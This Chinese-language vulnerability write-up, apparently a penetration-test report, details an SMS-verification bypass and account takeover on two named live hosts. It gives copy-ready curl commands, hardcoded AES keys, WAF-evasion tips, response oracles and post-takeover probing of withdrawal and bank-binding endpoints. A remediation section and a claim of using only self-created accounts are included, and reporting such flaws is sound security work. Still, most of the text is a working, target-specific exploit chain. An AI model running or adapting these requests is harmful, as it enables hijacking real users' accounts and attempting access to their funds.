# /actForPhone 短信二次因子全线失效：sendPC 明文回吐验证码 → forgetPwd 零身份校验重置口令 → 账号接管（跨宿主同一账号/验证码库）

> vuln_class: auth-validate control（二次因子结构性失效）｜severity: critical
> 泄露面：`sendPC` 响应体 `code` 字段 ｜ 提权面：`forgetPwd` 无原口令/无 token/无操作者身份校验

## 1. 前置条件

- **零凭据**：不需要登录、不需要原口令、不需要 Cookie/token。
- **只需目标手机号明文**：`sendPC` 对未注册号同样发码（发码与账号存在性解耦），`action=2` 对未注册号回「该用户不存在」，可作存在性 oracle。
- `curl -sk --noproxy '*'` 直连 + iPhone/H5 UA，串行 ≥3s（WAF 有 UA/频次卡口；走代理会得到空回或 HTTP 000）。
- 两个等价入口（同一后端、同一 docroot `/www/wwwroot/mdproject/proxy_api/public`）：
  - `https://md5892.com:8072`（免 `--resolve`）
  - `https://md972.com:9928`（需 `--resolve md972.com:9928:20.189.122.89` + SNI）
- AES 契约（H5 JS 硬编码，换构建即失效）：`key=l0FwmUSU7iDMNhdL`、`IV=IOWGygDLuKWmEn7U`，AES-128-CBC/PKCS7/base64。
  - `sendPC` 的 `name` 用**明文手机号**；
  - `login` / `regForPhone` 的 `name`/`password` 用**密文**（需 urlencode）。

## 2. 第一步：零凭据取码（唯一出码形状）

```bash
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1'
B='https://md5892.com:8072'

curl -sk --noproxy '*' -A "$UA" -X POST "$B/actForPhone/sendPC" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "name=13900013604&action=2&code=&soft_alias=qzc&version=36&channel=h5&source=web"
```

实测回执（2026-11-11，自建号）：

```http
HTTP/1.1 200 OK

{"status":"_0000","message":"发送成功","pet_name":"","code":"2916"}
```

**判据**：200 且响应体 `code` 字段直接给出 4 位短信验证码。

> 参数说明：历史材料里 `source=web` 曾被文本替换污染成 `soucommand execution validation=web`（`source` 含 `rce` 子串被替换），真实字段名是 `source`。核心参数只有 `name` + `action`，其余照抄前端即可。

## 3. 三动作共用同一可读通道

| action | 业务场景 | 实测回执 | 结论 |
|---|---|---|---|
| 1 | 注册 | 全新未注册号 → 200/83B `{"status":"_0000","message":"发送成功","code":"6385"}` | 发码与账号存在性解耦 |
| 2 | 找回密码 | 已注册号 → 200/83B `code=2916/7222/3193`；同号未注册 → 200/67B「该用户不存在」 | 同号两动作反向分叉，排除统一拦截页 |
| 3 | 绑卡/签约 | 已注册号 → 200/83B `code=4067/1216` | 与注册/找回共用同一通道 |

**反向分叉的意义**：同一手机号 action=1 返回 `_0000` 发码、action=2 返回 `_0001` 该用户不存在，可区分的业务响应证明是真实业务分叉，不是固定错误包或 WAF 统一拦截页。

软限流（120B「发送失败,请联系管理员」）触发时 **`code` 照样回吐**，可继续使用。

## 4. 第二步：forgetPwd 重置口令（两套前端契约，均已实测成单）

### 4.1 md5892 版：`phone` / `password` 走 AES

```bash
curl -sk --noproxy '*' -A "$UA" -X POST "https://md5892.com:8072/actForPhone/forgetPwd" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "phone=<AES(手机号)>&code=<4位码>&password=<AES(新口令)>&version=36&channel=h5&source=web"
# → 200 {"status":"_0000","message":"重置密码成功"}
```

### 4.2 md972 版：`name` 明文 + `new_password=md5(新口令)`

```bash
curl -sk --noproxy '*' -A "$UA" -X POST "https://md972.com:9928/actForPhone/forgetPwd" \
  --resolve md972.com:9928:20.189.122.89 \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "name=13900013604&new_password=<md5(新口令)>&code=2916"
# → HTTP 200 / 67B {"status":"_0000","message":"重置密码成功"}
```

**关键**：这两种形状不能混用。用错形状会撞 97B「密码需要数字与字母组成」的密码强度门——该门**早于验证码校验**，不要据此判定「码无效」。此外该方法不校验原口令、不校验 token、不校验任何操作者身份，只比对 `code`。

## 5. 第三步：新口令登录，取回真实会话

```bash
curl -sk --noproxy '*' -A "$UA" -X POST "$B/actForPhone/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "name=<AES(手机号)>&password=<AES(新口令)>&version=36&channel=h5&source=web"
```

实测回执（md5892，自建号 13900013604）：

```http
HTTP/1.1 200
{"status":"_0000","nick_name":"13900013604","pet_name":"probe72743d","real_name":"*测试",
 "credent_no":"110***********1233","uid":"7103","tixian_balance":"0","token":"<REDACTED>"}
```

至此「回显码 → 重置 → 登录」三环全部动态跑通，接管成单。

## 6. 跨宿主同库证明（目标①的判定方法）

```
md972.com:9928   POST /actForPhone/sendPC    name=13900013607&action=2          → 200/83B  code=5492
md5892.com:8072  POST /actForPhone/forgetPwd name=13900013607&new_password=md5(<新口令>)&code=5492
                                                                               → 200/67B 「重置密码成功」
md972.com:9928   POST /actForPhone/login     name=AES(13900013607)&password=AES(<新口令>)
                                                                               → 200/1121B status=_0000 uid=7108 token=<REDACTED>
```

**A 宿主发出的码在 B 宿主校验通过** ⇒ 两域共用同一 member 表与同一验证码存储；配合同 docroot、同内网地址互为印证。反向（md5892 发码、md972 校验）同理。

## 7. 接管之后：能做什么 / 边界在哪（同轮实测，如实记录）

用接管令牌可直接调用资金端点（`/actForPhone/tixianForPhone`、`/actForPhone/ajaxbangdingForPhone`、`mybanklist`）。但提现闭环有卡点，别浪费时间重走：

| 动作 | 请求 | 回执 |
|---|---|---|
| 绑支付宝档 | sendPC action=3 → code=1216 → `ajaxbangdingForPhone{token,banktype=2,bankNumber=<号>,bankMobile=<号>,code}` | 200/35B「绑定成功」 |
| 回读收款档 | `mybanklist{token}` | `ailarr=[{id:3862,uid:7103,bank:"支付宝",bank_no:"139 **** 04",bank_type:2,is_bind:0,signLink:""}]` |
| 提现（自有档） | `tixianForPhone{token,money=1500,banktype=2,bankId=3862}` | 200/38B「请先绑定支付宝」 |
| 提现（跨账号档引用） | bankId=3849/3847/3860/99999999 | 同上，五发同 md5 |
| 签约 | `ajaxSignAlipayPhone{token,id:3862}` | HTTP 500 调试页 |
| 金额门矩阵 | money=99&banktype=1 → 43B「不能小于100元」；100&banktype=1 → 38B「请先绑定支付宝」；1499&banktype=2 → 44B「不能小于1500元」；1500&banktype=2 → 38B；100 不带 banktype → 500 `Undefined variable: banktype` | — |

**结论（重要，证否）：**

1. 「请先绑定支付宝」判的是**签约态**（`is_bind` / `signLink`）而非收款档存在性，单靠 `ajaxbangdingForPhone` 不能越过；
2. `100` 元就是 `banktype=1` 银行卡档**自身的生产下限**，不存在「用 banktype=1 把默认 1500 降到 100 的金额门绕过」——该绕过主张（finding #517）在本环境反复被证否，不要再试；
3. `POST /actForPhone/tixianForPhone?money[]=1` → HTTP 500 / 33756B ThinkPHP 调试页回吐 `Bank.php:704-731` 的 `tixianForPhone()` 全文，方法体内**无 `sendPayCode` / `sendVarPayCode` / 资金密码（payPwd/withdrawpass）的任何调用** ⇒「提现无短信与资金密码二次校验」由源码直接成立；
4. 自建号 `tixian_balance=0` 且签约门未越过，本轮未做出 `_0000` 提现成单，零资金移动。

## 8. 判据汇总

| 步骤 | 成功判据 | 失败判据 |
|---|---|---|
| sendPC | 200 且 body 含 4 位 `code` | 74B「对不起,请求错误」= 形状错（用了 `phone=AES` 旧形状）；空 data = 未过 WAF |
| forgetPwd | 200「重置密码成功」 | 97B 密码强度门 = 字段名/编码不符，与码无关 |
| login | 200 + token / uid | 「密码错误」= 重置未生效；60B「登录失效」= 单会话模型下 token 被后续 login 顶掉 |
| 跨宿主 | A 宿主码在 B 宿主 forgetPwd 通过 | B 宿主回「验证码错误」= 不是同库（本次两宿主实测同库） |
| 绑卡 | 200「绑定成功」+ mybanklist 出现记录 | 「验证码错误」= 码过期（分钟级） |
| 提现 | 38B「请先绑定支付宝」= 签约态门（档在但未签约）；「不能小于100/1500元」= 金额门 | 想靠换 banktype 降门槛 → 不通 |

## 9. 影响与修复

- **影响**：任何人只要知道一个手机号，即可在数秒内重置口令并取得会话——无需原口令、无需社工、无需真实接收短信。该通道同时覆盖 action=1/2/3，注册、找回、绑卡、签约四类短信二次因子结构性全部失效。接管后可直接以受害者身份调用提现/绑卡/改资料端点。
- **修复**：
  1. `sendPC` 响应体彻底移除 `code` 字段及任何验证码相关信息（含失败态），验证码只经短信通道下发；
  2. `forgetPwd` 增加二次身份校验：校验原密码，或校验绑定身份要素（实名证件后四位 + 银行卡号），并对同号/同 IP 严格频控与失败锁定；
  3. 验证码一次性、短 TTL、绑定会话与设备指纹；按 action 分桶限流。
- **边界**：全程仅使用自建号池（1390001346x / 1390001347x / 1390001360x），未触碰真实用户账号、资金与订单；文中 token 已脱敏。

## 10. 复现脚本与逐发原始回执（落盘位置参考）

- 脚本：`validate_weakness_otp_takeover.py`、`validate_weakness_stage2.py`、`validate_weakness_stage3.py`、`fetch_full.py`
- 回执：`results.jsonl` + `bodies/*.body`（逐发可复核）
- 采集条件：python3 requests（`verify=False`、`proxies=None` 即直连回源）与 curl，iPhone H5 UA，串行 ≥3.2s